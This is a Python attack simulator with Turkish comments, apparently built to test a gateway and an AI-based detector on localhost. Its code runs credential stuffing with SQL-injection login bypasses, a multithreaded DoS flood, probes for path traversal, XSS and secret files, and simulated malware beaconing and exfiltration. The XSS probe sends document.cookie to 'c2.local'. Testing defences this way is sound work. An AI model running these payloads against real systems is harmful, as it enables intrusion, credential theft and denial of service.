import argparse
import time
import random
import threading
import logging
import base64
import os
import secrets
import string
import httpx

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s"
)
logger = logging.getLogger("simulation.attacks")

DEFAULT_GATEWAY_URL = "http://localhost:80"

# Realistic Modern Browser User-Agents for Evasion / Spoofing
SPOOFED_USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36 Edg/127.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
]

def get_spoofed_headers() -> dict:
    return {
        "User-Agent": random.choice(SPOOFED_USER_AGENTS),
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "tr-TR,tr;q=0.9,en-US;q=0.8",
        "Referer": "https://www.google.com/search?q=magaza+giris",
        "Connection": "keep-alive"
    }

# --- 1. Realistic Credential Stuffing & SQLi Auth Bypass Brute Force ---
def run_bruteforce(target_url: str, duration: int):
    """
    Gerçekçi Çok Vektörlü Kaba Kuvvet & SQL Injection Yetki Aşımı (Auth Bypass):
    - User-Agent sahtelemesi ve başlık rotasyonu
    - Gerçek sızıntı veri tabanlarından alınmış kullanıcı ve şifre kombinasyonları
    - SQL Injection kimlik doğrulama atlatma (Auth Bypass) payloadları
    - Değişken jitter (0.10s - 0.28s) ile kural motoru atlatma
    """
    logger.info("🚨 ÇOK VEKTÖRLÜ BRUTE-FORCE & SQLi AUTH BYPASS BAŞLATILDI -> Hedef: %s/auth/login | Süre: %ds", target_url, duration)
    logger.info("Taktik: Credential Stuffing + SQLi Auth Bypass (' OR '1'='1'--) + Değişken Jitter")

    target_users = [
        "admin", "root", "support", "administrator", "yasir", "service", "backup", "manager",
        "admin' OR '1'='1'--", "' OR 1=1 LIMIT 1--", "admin' #", "' UNION SELECT 'admin','secret123'--"
    ]
    passwords = [
        "123456", "admin123", "password", "P@ssw0rd2024", "toor", "qwerty123",
        "welcome1", "12345678", "secret123", "letmein", "login2026", "pass1234",
        "' OR '1'='1", "1' or '1' = '1' --", "admin'/*"
    ]

    end_time = time.time() + duration
    total_attempts = 0
    total_401 = 0
    blocked = False

    while time.time() < end_time and not blocked:
        user = random.choice(target_users)
        pwd = random.choice(passwords)
        headers = get_spoofed_headers()

        # SQLi URL parametresi enjeksiyonu denemesi (%20 bypass)
        query_param = ""
        if random.random() < 0.35:
            sqli_param = random.choice(["?redirect=admin'--", "?next=1' OR '1'='1", "?from=login' UNION SELECT 1--"])
            query_param = sqli_param

        try:
            with httpx.Client(timeout=1.5) as client:
                resp = client.post(
                    f"{target_url}/auth/login{query_param}",
                    json={"username": user, "password": pwd},
                    headers=headers
                )
                total_attempts += 1

                if resp.status_code == 401:
                    total_401 += 1
                    if total_attempts % 3 == 0:
                        logger.info("[401] Deneme #%d: '%s:%s' reddedildi (User-Agent: Spoofed)", total_attempts, user, pwd)
                elif resp.status_code == 403:
                    blocked = True
                    logger.warning("🛡️ BAŞARILI SAVUNMA: Gateway (Nginx) IP'yi ENGELLENDİ! (HTTP 403 Forbidden)")
                    logger.info("Toplam %d denemede saldırgan durduruldu.", total_attempts)
                    break
        except Exception:
            pass

        # Realistic Jitter to evade simple fixed-window static rate limits
        time.sleep(random.uniform(0.10, 0.28))

    logger.info("Brute-force Tamamlandı. Toplam Deneme: %d, Yetki Hatası (401): %d, Engellendi mi: %s", total_attempts, total_401, blocked)

# --- 2. Multi-Vector Asymmetric Pulsating Wave L7 DoS ---
def run_dos(target_url: str, duration: int, rps: int):
    """
    Çok Vektörlü Asimetrik L7 DoS (Pulsating Wave + High-Entropy Cache-Buster + Heavy JSON Flood):
    - Darbe dalgaları (Burst Waves: 2.5s şiddetli, 0.5s duraklama)
    - Yüksek entropili rastgele hex/sembol önbellek atlatma parametreleri
    - Ağır ve büyük boyutlu JSON POST /orders istekleri
    - Sunucu kaynaklarını (CPU/bellek/upstream bağlantı) tüketme taktiği
    """
    logger.info("🚨 ÇOK VEKTÖRLÜ ASİMETRİK DoS BAŞLATILDI -> Hedef: %s | Hedef RPS: %d | Süre: %ds", target_url, rps, duration)
    logger.info("Taktik: Pulsating Waves + Yüksek Entropili Cache-Buster + Asimetrik Heavy POST Flood")

    end_time = time.time() + duration
    total_sent = 0
    blocked_count = 0
    lock = threading.Lock()

    worker_count = min(max(rps // 5, 4), 20)
    base_worker_delay = float(worker_count) / max(rps, 5)

    def attack_worker():
        nonlocal total_sent, blocked_count
        while time.time() < end_time:
            # Pulsating wave: her 4 saniyenin 1 saniyesinde dalga çukuru (trough)
            current_sec = int(time.time()) % 4
            is_trough = (current_sec == 3)
            pace_sleep = base_worker_delay * (2.2 if is_trough else 0.85)

            headers = get_spoofed_headers()
            cb = f"{secrets.token_hex(6)}_{random.randint(1000, 9999)}"

            try:
                with httpx.Client(timeout=1.0) as client:
                    if random.random() < 0.65:
                        resp = client.get(f"{target_url}/orders?_cb={cb}&v={random.randint(100, 999)}", headers=headers)
                    else:
                        resp = client.post(
                            f"{target_url}/orders",
                            json={
                                "item_id": f"flood-heavy-{random.randint(1, 100)}",
                                "quantity": random.randint(10, 50),
                                "price": 9999.0
                            },
                            headers=headers
                        )

                    with lock:
                        total_sent += 1
                        if resp.status_code == 403:
                            blocked_count += 1
                            if blocked_count == 1:
                                logger.warning("🛡️ BAŞARILI SAVUNMA: Nginx Gateway IP'yi ENGELLENDİ (HTTP 403)!")
            except Exception:
                pass

            time.sleep(max(pace_sleep, 0.01))

    threads = []
    for _ in range(worker_count):
        t = threading.Thread(target=attack_worker)
        t.daemon = True
        threads.append(t)
        t.start()

    for t in threads:
        t.join(timeout=duration + 1.0)

    logger.info("DoS Tamamlandı. Toplam Gönderilen: %d, Engellenen (403): %d", total_sent, blocked_count)

# --- 3. OWASP Web Exploit & Attack Surface Recon Scanner ---
def run_scan(target_url: str, count: int = 40):
    """
    Gelişmiş OWASP Web Zafiyet & Keşif Taraması (Web Exploit & Recon Scanner):
    - SQL Injection (SQLi) Probları (' UNION SELECT ..., OR 1=1--)
    - Siteler Arası Betik Çalıştırma (XSS) Probları (<script>, alert, document.cookie)
    - Dizin ve Yol Geçişi (Path Traversal / LFI: ../../../../etc/passwd, ..%2f..%2f)
    - Hassas Dosya ve API Fuzzing (.env, .git/config, backup.sql, actuator, swagger)
    """
    logger.info("🚨 OWASP WEB ZAFİYET & KEŞİF TARAMASI BAŞLATILDI -> Hedef: %s | Uç Nokta Sayısı: %d", target_url, count)
    logger.info("Taktik: SQLi + XSS + Path Traversal/LFI + Hassas Konfigürasyon ve API Fuzzing")

    exploit_and_recon_payloads = [
        # SQL Injection Probları
        "/orders?id=1'%20UNION%20SELECT%20null,username,password%20FROM%20users--",
        "/orders/verify?token=1'%20OR%201=1--",
        "/orders?category='OR'a'='a",
        "/orders?filter=1;WAITFOR%20DELAY%20'0:0:5'--",
        "/orders?sort=(SELECT(CASE%20WHEN(1=1)%20THEN%201%20ELSE%200%20END))",
        # XSS Probları
        "/orders?search=%3Cscript%3Efetch('http://c2.local/steal?c='%2Bdocument.cookie)%3C/script%3E",
        "/orders?q=javascript:alert(1)",
        "/orders?name=%3Cimg%20src=x%20onerror=alert(document.domain)%3E",
        "/orders?keyword=%22%3E%3Csvg/onload=alert('XSS')%3E",
        # Path Traversal & LFI Probları
        "/orders/../../../../etc/passwd",
        "/orders/..%2f..%2f..%2fetc%2fshadow",
        "/orders/..%252f..%252f..%252fwindows%252fwin.ini",
        "/orders/....//....//....//etc/hosts",
        "/orders/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        # Hassas Konfigürasyon, Veri Tabanı & Gizli Dosyalar
        "/.env",
        "/.env.local",
        "/.git/HEAD",
        "/.git/config",
        "/admin/backup.sql",
        "/database.sql",
        "/dump.sql",
        "/backup.tar.gz",
        "/config.json",
        "/.aws/credentials",
        # Çerçeve ve API Zafiyet Yolları
        "/actuator/env",
        "/actuator/health",
        "/v2/api-docs",
        "/swagger.json",
        "/api/v1/debug",
        "/api/private",
        "/admin/users",
        "/server-status",
        "/phpmyadmin/index.php",
        "/wp-login.php",
        "/wp-config.php",
        "/cgi-bin/test",
        "/console",
        "/debug/vars"
    ]

    scanned = 0
    blocked = False

    for ep in exploit_and_recon_payloads[:count]:
        if blocked:
            break
        headers = get_spoofed_headers()
        url = f"{target_url}{ep}"

        try:
            with httpx.Client(timeout=1.2) as client:
                resp = client.get(url, headers=headers)
                scanned += 1
                if resp.status_code == 404:
                    logger.info("[404] Zafiyet/Keşif probu tarandı: '%s'", ep)
                elif resp.status_code in (400, 422, 500):
                    logger.info("[%d] İstismar probuna sunucu yanıtı: '%s'", resp.status_code, ep)
                elif resp.status_code == 403:
                    is_gw_block = ("text/html" in resp.headers.get("content-type", "") or "nginx" in resp.text.lower()) and not ("application/json" in resp.headers.get("content-type", "") and "detail" in resp.text)
                    if is_gw_block:
                        blocked = True
                        logger.warning("🛡️ BAŞARILI SAVUNMA: Şüpheli Tarayıcı/İstismarcı IP Gateway Seviyesinde ENGELLENDİ!")
                        break
                    else:
                        logger.info("[%d] Uygulama yanıtı (Upstream 403): '%s'", resp.status_code, ep)
        except Exception:
            pass

        time.sleep(random.uniform(0.03, 0.07))

    logger.info("Tarama Bitti. Taranan: %d, Engelleme: %s", scanned, blocked)

# --- 4. Realistic Flash Crowd (Viral Campaign Surge) ---
def run_flash_crowd(target_url: str, duration: int, total_requests: int):
    """
    Gerçekçi Meşru İzdiham (Flash Crowd):
    - Farklı X-Forwarded-For (sanal IP) başlıkları ile dağıtık tekil müşteri kimliği simülasyonu
    - %100 Meşru İstekler: Tüm istekler 200 OK döner, hata oranı %0'dır.
    - Amaç: Güvenlik Müfettişinin (LLM 2) ve DL modelinin masum müşterileri ayırt edip VETO etmesini test etmek.
    """
    logger.info("🌟 MEŞRU FLASH CROWD (İNDİRİM İZDİHAMI) BAŞLATILDI -> Hedef: %s/orders | İstek: %d", target_url, total_requests)
    logger.info("Karakteristik: Çok sayıda tekil müşteri, %0 hata oranı, 200 OK yanıtlar.")

    virtual_ips = [f"198.51.100.{i}" for i in range(10, 40)]
    end_time = time.time() + duration
    completed = 0
    lock = threading.Lock()

    def client_worker():
        nonlocal completed
        while time.time() < end_time and completed < total_requests:
            headers = get_spoofed_headers()
            headers["X-Forwarded-For"] = random.choice(virtual_ips)
            try:
                with httpx.Client(timeout=2.0) as client:
                    resp = client.get(f"{target_url}/orders", headers=headers)
                    if resp.status_code == 200:
                        with lock:
                            completed += 1
            except Exception:
                pass
            time.sleep(random.uniform(0.02, 0.08))

    threads = []
    for _ in range(12):
        t = threading.Thread(target=client_worker)
        t.daemon = True
        threads.append(t)
        t.start()

    for t in threads:
        t.join(timeout=duration + 1.0)

    logger.info("Flash Crowd Tamamlandı. Başarılı Alışveriş İsteği: %d (Hata Oranı: %%0)", completed)

# --- 5. Stealth Malware, C2 Beaconing & Exfiltration ---
def run_malware(target_url: str, duration: int = 12, infected_ip: str = "172.18.0.99"):
    """
    Gelişmiş Zararlı Yazılım (Malware) Davranışı & Enfekte Host Simülasyonu:
    Bileşenler:
      (a) Stealth C2 Beaconing: Düşük jitter (~0.75s ±0.02s) ile periyodik C2 heartbeat ping istekleri,
          yüksek entropili Base64 oturum anahtarları ("session=<high_entropy_b64>").
      (b) Veri Sızdırma (Data Exfiltration): /orders/export uç noktasından büyük hacimli veri çekimi.
      (c) Yanal Hareket (Lateral Movement Reconnaissance): İç servis uç noktalarını (/auth/tokens, /orders/export, /payment/keys) tarama.
    """
    logger.info("🚨 ZARARLI YAZILIM (MALWARE) DAVRANIŞI SİMÜLASYONU BAŞLATILDI -> Hedef: %s | Süre: %ds", target_url, duration)
    logger.info("Taktik: Düşük Jitter C2 Beaconing (Base64 Tokens) + Toplu Veri Sızdırma (/orders/export) + Yanal Keşif")

    end_time = time.time() + duration
    c2_user_agent = "Backdoor.Beacon/2.1 (x64; Stealth)"
    beacon_count = 0
    exfil_bytes = 0
    lateral_probes = 0
    blocked = False

    def beacon_worker():
        nonlocal beacon_count, blocked
        while time.time() < end_time and not blocked:
            # Yüksek entropili C2 şifrelenmiş oturum anahtarı simülasyonu
            session_b64 = base64.b64encode(secrets.token_bytes(24)).decode("ascii")
            headers = {
                "User-Agent": c2_user_agent,
                "X-Forwarded-For": infected_ip,
                "Accept": "application/json"
            }
            try:
                with httpx.Client(timeout=1.5) as client:
                    resp = client.get(
                        f"{target_url}/orders?beacon=heartbeat&id={beacon_count}&session={session_b64}",
                        headers=headers
                    )
                    beacon_count += 1
                    if resp.status_code == 403:
                        blocked = True
                        logger.warning("🛡️ BAŞARILI SAVUNMA: Enfekte Host Nginx Gateway Seviyesinde ENGELLENDİ / İZOLE EDİLDİ!")
                        break
            except Exception:
                pass
            time.sleep(random.uniform(0.73, 0.77))

    def exfiltration_worker():
        nonlocal exfil_bytes, blocked
        while time.time() < end_time and not blocked:
            headers = {
                "User-Agent": c2_user_agent,
                "X-Forwarded-For": infected_ip,
                "Accept": "application/json"
            }
            try:
                with httpx.Client(timeout=3.0) as client:
                    resp = client.get(f"{target_url}/orders/export", headers=headers)
                    if resp.status_code == 200:
                        exfil_bytes += len(resp.content)
                    elif resp.status_code == 403:
                        blocked = True
                        break
            except Exception:
                pass
            time.sleep(random.uniform(1.2, 1.8))

    def lateral_worker():
        nonlocal lateral_probes, blocked
        internal_targets = [
            "/auth/tokens",
            "/orders/export",
            "/payment/keys",
            "/internal/admin",
            "/auth/health"
        ]
        while time.time() < end_time and not blocked:
            ep = random.choice(internal_targets)
            headers = {
                "User-Agent": c2_user_agent,
                "X-Forwarded-For": infected_ip
            }
            try:
                with httpx.Client(timeout=1.5) as client:
                    resp = client.get(f"{target_url}{ep}", headers=headers)
                    lateral_probes += 1
                    if resp.status_code == 403:
                        blocked = True
                        break
            except Exception:
                pass
            time.sleep(random.uniform(0.9, 1.5))

    threads = [
        threading.Thread(target=beacon_worker, daemon=True),
        threading.Thread(target=exfiltration_worker, daemon=True),
        threading.Thread(target=lateral_worker, daemon=True)
    ]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=duration + 1.0)

    logger.info("Malware Simülasyonu Bitti. Beaconing: %d, Sızdırılan Veri: %d Byte, Yanal Tarama: %d, Engellendi mi: %s", beacon_count, exfil_bytes, lateral_probes, blocked)

# --- 6. Chaos / Fault Injection ---
def inject_chaos(target_payment_url: str, mode: str):
    if mode == "fail":
        logger.warning("💥 Arıza Enjeksiyonu: Ödeme servisine 500 dahili sunucu hatası enjekte ediliyor...")
        httpx.post(f"{target_payment_url}/chaos/fail?enable=true")
    elif mode == "latency":
        logger.warning("⏳ Arıza Enjeksiyonu: Ödeme servisine 5.0 saniye yapay gecikme enjekte ediliyor...")
        httpx.post(f"{target_payment_url}/chaos/latency?seconds=5.0")
    elif mode == "recover":
        logger.info("🔄 Arıza İyileştirme: Ödeme servisi normale döndürülüyor...")
        httpx.post(f"{target_payment_url}/chaos/fail?enable=false")
        httpx.post(f"{target_payment_url}/chaos/latency?seconds=0.0")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Gerçekçi Siber Savunma ve Saldırı Simülatörü")
    parser.add_argument("--type", choices=["dos", "bruteforce", "scan", "flash_crowd", "malware", "chaos_fail", "chaos_latency", "chaos_recover"], required=True)
    parser.add_argument("--url", default=DEFAULT_GATEWAY_URL, help="Gateway URL")
    parser.add_argument("--payment-url", default="http://localhost:8000", help="Payment service URL")
    parser.add_argument("--duration", type=int, default=8, help="Süre (saniye)")
    parser.add_argument("--rps", type=int, default=50, help="İstek hızı")

    args = parser.parse_args()

    if args.type == "dos":
        run_dos(args.url, args.duration, args.rps)
    elif args.type == "bruteforce":
        run_bruteforce(args.url, args.duration)
    elif args.type == "scan":
        run_scan(args.url)
    elif args.type == "flash_crowd":
        run_flash_crowd(args.url, args.duration, args.rps * args.duration)
    elif args.type == "malware":
        run_malware(args.url, args.duration)
    elif args.type in ["chaos_fail", "chaos_latency", "chaos_recover"]:
        mode = args.type.replace("chaos_", "")
        inject_chaos(args.payment_url, mode)
